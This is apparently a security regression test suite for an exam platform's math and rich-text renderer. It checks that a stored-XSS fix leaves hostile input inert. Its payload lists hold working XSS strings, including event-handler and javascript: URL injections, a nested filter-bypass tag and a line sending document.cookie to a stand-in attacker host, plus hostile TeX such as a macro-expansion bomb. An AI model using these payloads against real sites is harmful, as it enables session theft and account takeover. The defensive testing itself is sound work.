// test-xss-math-rendering.mjs
//
// Security regression suite for the stored-XSS sink fixed on 2026-12-12.
// `renderMathAndFormatting` feeds `dangerouslySetInnerHTML` in MathText and
// RichContent. Previously, prose was never entity-encoded (only `<` NOT
// followed by a letter was replaced), so any question / rich-text node /
// imported document containing `<img onerror=…>` or `<script>` executed in
// candidate, marker and super-admin browsers.
//
// Invariant proved below for prose: after removing the FIXED tags the
// renderer itself generates, the output contains no `<` or `>` whatsoever.

import { installTypeScriptLoader } from "./_harness-modules.mjs";
await installTypeScriptLoader();
import assert from "node:assert/strict";

const { renderMathAndFormatting, escapeHtml } = await import("../src/lib/mathRender.ts");
const { renderLatex } = await import("../src/lib/content.ts");

let checks = 0;
function pass(message) {
  checks += 1;
  console.log(`  ✓ ${message}`);
}

const GENERATED_PROSE_TAGS = /<\/?strong>|<br\/>|<span class="exam-mark-discreet[^"]*">|<\/span>/g;

/** Every angle bracket in prose output must belong to our fixed safe tags. */
function assertNoInjectableMarkup(html, label) {
  const residual = html.replace(GENERATED_PROSE_TAGS, "");
  assert(!residual.includes("<") && !residual.includes(">"), `${label}: unexpected raw angle bracket in ${JSON.stringify(html)}`);
  assert(!/javascript:/i.test(html.replace(/&lt;.*?&gt;/gs, "").replace(/<span class="exam-mark-discreet[^"]*">/g, "")), `${label}: javascript: scheme leaked`);
}

// ── 1. Stored-XSS payloads across every prose shape ─────────────────────────
const payloads = [
  "<script>alert(document.cookie)</script>",
  "<img src=x onerror=alert(1)>",
  "<svg onload=alert(1)>",
  "<svg/onload=fetch('https://evil.example/'+document.cookie)>",
  "<iframe src='https://evil.example'></iframe>",
  "<a href='javascript:alert(1)'>click</a>",
  "<details open ontoggle=alert(1)>",
  "<input autofocus onfocus=alert(1)>",
  "</style><script>alert(1)</script>",
  "<math><mtext><script>alert(1)</script></mtext></math>",
  "**<img src=x onerror=alert(1)>**",
  "Question 1 **[4 marks]** <script>alert(1)</script>",
  "Line one\n<img src=x onerror=alert(1)>\nLine three",
  "&lt;script&gt;alert(1)&lt;/script&gt;",
  "<scr<script>ipt>alert(1)</scr</script>ipt>",
  "<body onload=alert(1)>",
  "<div style=\"background:url('javascript:alert(1)')\">x</div>",
];

for (const payload of payloads) {
  const html = renderMathAndFormatting(payload);
  // The bracket invariant already makes live tags/handlers impossible: every
  // `<…>` in the output is one of our fixed, attribute-free safe tags.
  assertNoInjectableMarkup(html, payload);
  assert(!/<script/i.test(html), `no live <script> for ${payload}`);
  assert(!/<(img|svg|iframe|a|input|details|body|div|math)\b/i.test(html), `no live element for ${payload}`);
}
pass(`${payloads.length} stored-XSS prose payloads are fully neutralised`);

// ── 2. Entities & double-encoding behaviour ─────────────────────────────────
assert.equal(escapeHtml(`<a href="x" data-y='z'>&`), "&lt;a href=&quot;x&quot; data-y=&#39;z&#39;&gt;&amp;");
const preEncoded = renderMathAndFormatting("&lt;img src=x onerror=alert(1)&gt;");
assert(preEncoded.includes("&amp;lt;img"), "pre-encoded entities cannot decode back into live markup");
pass("escapeHtml encodes all five HTML metacharacters and prevents double-decode");

// ── 3. Math segments: KaTeX stays safe, including hostile TeX ────────────────
const hostileTex = [
  "$\\text{<img src=x onerror=alert(1)>}$",
  "$$\\text{<script>alert(1)</script>}$$",
  "\\(\\href{javascript:alert(1)}{click me}\\)",
  "$\\htmlClass{evil}{x}$",
  "$\\includegraphics{https://evil.example/x.png}$",
  "$\\def\\a{\\a\\a}\\a$",
];
for (const tex of hostileTex) {
  const started = Date.now();
  const html = renderMathAndFormatting(tex);
  assert(Date.now() - started < 5000, `hostile TeX renders in bounded time: ${tex}`);
  assert(!/<(script|img|iframe)\b/i.test(html), `no live HTML element from TeX ${tex}`);
  assert(!/href="javascript:/i.test(html), `no javascript: href from TeX ${tex}`);
  assert(!/url\(['"]?javascript:/i.test(html), `no CSS javascript: url from TeX ${tex}`);
}
pass("hostile KaTeX inputs (text HTML, javascript: href, htmlClass, includegraphics, expansion bomb) are safe");

// renderLatex (RichContent math nodes) uses the same trust:false contract.
assert(!/href="javascript:/i.test(renderLatex("\\href{javascript:alert(1)}{x}", false)));
assert(!/<img/i.test(renderLatex("\\text{<img src=x onerror=alert(1)>}", false)));
pass("renderLatex (rich-document math nodes) rejects scriptable output");

// ── 4. Non-regression: legitimate examination rendering is unchanged ────────
const inline = renderMathAndFormatting("The value of \\(x + 1\\) and $y - 2$ are equal.");
assert(inline.includes("katex"), "inline math renders");
pass("Inline \\(…\\) and $…$ mathematics still render through KaTeX");

const display = renderMathAndFormatting("Given \\[ S_n = \\frac{n}{2}(2a + (n-1)d) \\] and $$u_n = 2n$$");
assert(display.includes("katex-display"), "display math renders");
pass("Display \\[…\\] and $$…$$ mathematics still render in display mode");

const comparison = renderMathAndFormatting("Show that $x < y$ and $a > b$ with $A \\cap B$ and $u_n & v_n$ in $\\begin{array}{cc} a & b \\\\ c & d \\end{array}$.");
assert(comparison.includes("katex"), "math containing <, >, & still renders");
pass("LaTeX comparison and alignment operators (<, >, &) are preserved inside KaTeX");

const rawCommands = renderMathAndFormatting("Find \\mu and \\sigma, compute \\frac{1}{2} + \\sqrt{15}, and note \\le and \\Delta_n.");
assert(rawCommands.includes('class="katex"'), "raw LaTeX commands render");
pass("Raw LaTeX commands outside delimiters still render");

const prose = renderMathAndFormatting("It is worth $25 000 in year 1 and costs $10,240 total. Use 1.5 * IQR and 2 * 3 = 6.");
assert(prose.includes("$25 000") && prose.includes("$10,240"), "currency amounts stay literal");
assert(prose.includes("1.5 * IQR") && prose.includes("2 * 3 = 6"), "multiplication asterisks preserved");
pass("Currency protection and mathematical multiplication asterisks are preserved");

const marks = renderMathAndFormatting("Text with *** divider and **[2 marks]** and **[10 marks]** and **Question 1**.");
assert(!marks.includes("***") && !marks.includes("**"), "asterisk artifacts cleaned");
assert(marks.includes("(2 marks)") && marks.includes("(10 marks)"), "discreet mark chips rendered");
assert(marks.includes("<strong>Question 1</strong>"), "markdown bold preserved");
pass("Discreet mark presentation, bold markdown and artifact cleanup still work");

const inequalities = renderMathAndFormatting("If 5 < 6 and 7 > 4, then 5 < x < 10 holds.");
assert(inequalities.includes("5 &lt; 6") && inequalities.includes("7 &gt; 4") && inequalities.includes("5 &lt; x &lt; 10"), "prose inequalities display correctly");
pass("Plain-text inequalities (5 < 6, 5 < x < 10) render identically for candidates");

console.log(`\n✓ XSS & math rendering suite passed (${checks} checks)`);
